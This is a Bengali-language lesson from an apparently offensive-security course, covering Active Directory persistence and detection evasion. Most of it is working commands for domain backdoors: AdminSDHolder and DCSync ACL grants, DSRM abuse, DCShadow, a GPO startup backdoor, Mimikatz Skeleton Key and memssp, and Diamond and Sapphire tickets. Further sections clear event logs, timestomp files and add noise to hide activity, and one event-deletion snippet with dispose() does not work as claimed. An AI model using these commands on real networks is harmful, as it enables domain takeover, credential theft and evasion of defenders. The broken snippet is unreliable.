# ক্লাস ২০: Active Directory Persistence ও Detection Evasion 🕵️

> **লেভেল:** Elite | **প্রয়োজনীয় জ্ঞান:** Active Directory, Windows, Class 19

---

## 🎯 এই ক্লাসে যা শিখবেন

- AD Persistence mechanisms (DSRM, AdminSDHolder, DCShadow)
- ACL-based backdoors
- Skeleton Key ও Custom SSP ইনজেকশন
- Diamond ও Sapphire Ticket (modern techniques)
- Detection evasion in AD environments
- AD security monitoring best practices

---

## ১. Advanced Persistence — AdminSDHolder

```bash
# AdminSDHolder = AD protected groups এর template
# প্রতি ঘণ্টায় SDProp process → protected groups এর ACL restore করে
# Backdoor: আপনার user কে AdminSDHolder এ যোগ করুন
# → প্রতি ঘণ্টায় protected groups এ আপনার access restore হবে!

# ─── PowerView দিয়ে: ─────────────────────────────────────
Import-Module .\PowerView.ps1
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=corp,DC=local" \
  -PrincipalIdentity alice \
  -Rights All \
  -Verbose

# ─── Verify: ──────────────────────────────────────────────
Get-DomainObjectAcl -Identity AdminSDHolder |
  Where-Object {$_.SecurityIdentifier -eq (Get-ADUser alice).SID}

# ─── 60 মিনিট পর: alice → Domain Admins group এ write করতে পারবে!
# SDProp manually trigger করুন:
Invoke-ADSDPropagation   # (PowerView function)
```

---

## ২. DSRM (Directory Services Restore Mode) Backdoor

```bash
# DSRM = offline DC recovery এর local admin account
# এই password সেট করুন → যেকোনো সময় DC তে login!

# ─── DSRM password সেট করুন: ────────────────────────────
ntdsutil "set dsrm password" "reset password on server DC01"
  "q" "q"

# ─── Registry change: DSRM account network login enable ──
reg add HKLM\System\CurrentControlSet\Control\Lsa /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f

# ─── এখন remote login: ────────────────────────────────────
sekurlsa::pth /domain:DC01 /user:Administrator /ntlm:DSRM_HASH /run:cmd.exe
# অথবা:
psexec.exe \\DC01 -u DC01\Administrator -p DSRM_PASSWORD cmd.exe
```

---

## ৩. DCShadow — Rogue DC

```bash
# DCShadow = নিজের machine কে ক্ষণিকের জন্য DC হিসেবে দেখায়
# তারপর malicious changes real DC তে replicate করে!
# BlueTeam অনেক সময় ধরতে পারে না!

# ─── ২টি terminal দরকার: ─────────────────────────────────

# Terminal 1 — Listener চালু করুন (RPC server simulate):
lsadump::dcshadow /object:CN=alice,CN=Users,DC=corp,DC=local \
  /attribute:primaryGroupID /value:512  # Domain Admin!

# Terminal 2 — Replication trigger করুন (DA privilege দিয়ে):
lsadump::dcshadow /push

# অথবা SID History যোগ করুন:
lsadump::dcshadow /object:alice /attribute:SIDHistory /value:ENTERPRISE_ADMIN_SID
```

---

## ৪. ACL Backdoors

```bash
# DCSync backdoor via ACL:
# সাধারণ user কে DCSync permission দিন (stealth!)

# ─── PowerView দিয়ে: ─────────────────────────────────────
# আপনার user কে "Replicating Directory Changes" permission:
Add-DomainObjectAcl \
  -TargetIdentity "DC=corp,DC=local" \
  -PrincipalIdentity alice \
  -Rights DCSync

# এখন alice থেকে:
lsadump::dcsync /domain:corp.local /user:Administrator
# Domain Admin ছাড়াই DCSync!

# ─── AD User attribute backdoor ──────────────────────────
# alice → GenericAll on Domain Admin group:
Add-DomainObjectAcl \
  -TargetIdentity "Domain Admins" \
  -PrincipalIdentity alice \
  -Rights All

# এখন alice → নিজেকে Domain Admins এ যোগ করুন:
Add-DomainGroupMember -Identity "Domain Admins" -Members alice

# ─── GPO Backdoor ────────────────────────────────────────
# GPO তে backdoor binary add করুন:
New-GPO -Name "Windows Update" | New-GPLink -Target "DC=corp,DC=local"
# GPO তে startup script:
# \\corp.local\SYSVOL\corp.local\Policies\{GUID}\Machine\Scripts\Startup\backdoor.bat
```

---

## ৫. Skeleton Key

```bash
# Skeleton Key = DC LSASS এ patch করে universal password তৈরি
# সব user এর password হয় "mimikatz" (patch removed on reboot)

# ─── Mimikatz দিয়ে (Domain Admin থেকে): ─────────────────
# DC তে:
misc::skeleton

# এখন যেকোনো user:
# Original password অথবা "mimikatz"

# Login test:
Enter-PSSession -ComputerName DC01 -Credential (Get-Credential)
# Username: alice  Password: mimikatz → WORKS!
# Username: Administrator  Password: mimikatz → WORKS!

# ─── Custom SSP (Security Support Provider) ─────────────
# SSP = authentication package
# Malicious SSP inject → credential logging!

# Mimikatz:
misc::memssp  # memory তে SSP inject (no disk write, stealthy!)
# অথবা:
# HKLM\SYSTEM\CurrentControlSet\Control\Lsa → Security Packages
# malicious_ssp.dll যোগ করুন (reboot এর পর active)
```

---

## ৬. Diamond Ticket (Modern Approach)

```bash
# Diamond Ticket = Golden Ticket এর উন্নত version
# Real user এর TGT নিন → PAC তে modify করুন
# Less detectable কারণ real ticket reused হচ্ছে!

# ─── Rubeus দিয়ে: ─────────────────────────────────────────
.\Rubeus.exe diamond \
  /tgtdeleg \              # existing TGT delegate করুন
  /ticketuser:alice \
  /ticketuserid:1234 \     # Alice এর real RID
  /groups:512 \            # Domain Admins
  /krbkey:KRBTGT_AES_KEY \ # AES key (DCSync থেকে)
  /nowrap

# Diamond Ticket এর সুবিধা:
# ✓ Real ticket → realistic timestamp
# ✓ Proper encryption (AES)
# ✓ Golden Ticket detector bypass

# Sapphire Ticket:
.\Rubeus.exe sapphire \
  /domain:corp.local \
  /dc:DC01.corp.local \
  /user:Administrator \    # impersonate
  /krbkey:KRBTGT_AES \
  /ptt
```

---

## ৭. Detection Evasion — OPSEC in AD

```powershell
# ─── Event Log Clearing ──────────────────────────────────
wevtutil cl Security  # Security log clear
wevtutil cl System
# → Event 1102 (Log Cleared) তৈরি হয় → suspicious!

# Stealth approach:
# Specific event delete করুন:
$events = Get-WinEvent -LogName Security |
  Where-Object {$_.Id -in @(4624,4625,4768,4769)} # logon, kerberos
$events | ForEach-Object { $_.dispose() }

# ─── Timestomping (file time বদলান) ──────────────────────
$file = Get-Item "C:\Windows\System32\evil.dll"
$file.CreationTime = "01/01/2020 10:00:00"
$file.LastWriteTime = "01/01/2020 10:00:00"
$file.LastAccessTime = "01/01/2020 10:00:00"

# ─── Avoiding Honey Accounts ─────────────────────────────
# কিছু Blue Team honey user রাখে (decoy admin accounts)
# Login করলেই alert!
# Check: account কি unused? account for 1+ year not logged in?
# PingCastle বা BloodHound দিয়ে চেক করুন

# ─── OPSEC Kerberos settings ─────────────────────────────
# Lifetime কমান (detection window কমায়):
.\Rubeus.exe golden /lifetime:10 ...  # 10 minute TGT

# Encryption ঠিক রাখুন:
# RC4 (NTLM) → detectable (AES preferred)
.\Rubeus.exe ... /enctype:aes256    # AES256 is normal

# ─── Log Noise Create ─────────────────────────────────────
# Decoy activity তৈরি করুন → real activity hide:
for ($i=0; $i -lt 100; $i++) {
    $null = Get-ADUser -Filter * -Properties *  # lots of read queries
    Start-Sleep -Milliseconds (Get-Random -Min 100 -Max 1000)
}
```

---

## ৮. AD Attack Chain — Full Example

```
Complete AD Compromise Path:

1. Initial Access:
   Phishing → user foothold (PowerShell agent)

2. Enumeration:
   SharpHound collect → BloodHound import
   "Find Shortest Path to Domain Admin" query

3. Lateral Movement:
   Alice → Bob (Kerberoasting: SPN service account)
   hash crack → service account password
   service account → IT OU (PowerView check)
   IT OU → local admin on JUMP01

4. Privilege Escalation:
   JUMP01 local admin → mimikatz
   sekurlsa::logonpasswords → IT admin credentials
   IT admin → DCSync permission (BloodHound path)

5. Domain Domination:
   DCSync → krbtgt hash
   Golden Ticket → Domain Admin everywhere

6. Forest Attack:
   Child → Parent (extra-sid attack)
   Enterprise Admin → all forests!

7. Persistence:
   DCShadow backdoor user
   AdminSDHolder ACL
   Skeleton Key (temporary)
   Diamond Ticket (long-term)

Tools Used:
├── BloodHound CE (GitHub)
├── impacket suite
├── CrackMapExec
├── Mimikatz
├── Rubeus
└── PowerView
```

---

## ✅ চেকলিস্ট

- [ ] AdminSDHolder backdoor তৈরি করেছি
- [ ] DSRM backdoor concept বুঝি
- [ ] ACL দিয়ে DCSync permission দিয়েছি
- [ ] DCShadow concept বুঝি (theoretical)
- [ ] Skeleton Key inject করেছি (lab)
- [ ] Diamond Ticket vs Golden Ticket পার্থক্য বুঝি
- [ ] Full AD attack chain map করতে পারি
- [ ] PurpleKnight বা PingCastle দিয়ে AD health check করেছি

---

[⬅️ Class 19: AD Attacks](class-19.md) | [🏠 হোম](README.md) | [➡️ Class 21: Red Team Infrastructure](class-21.md)
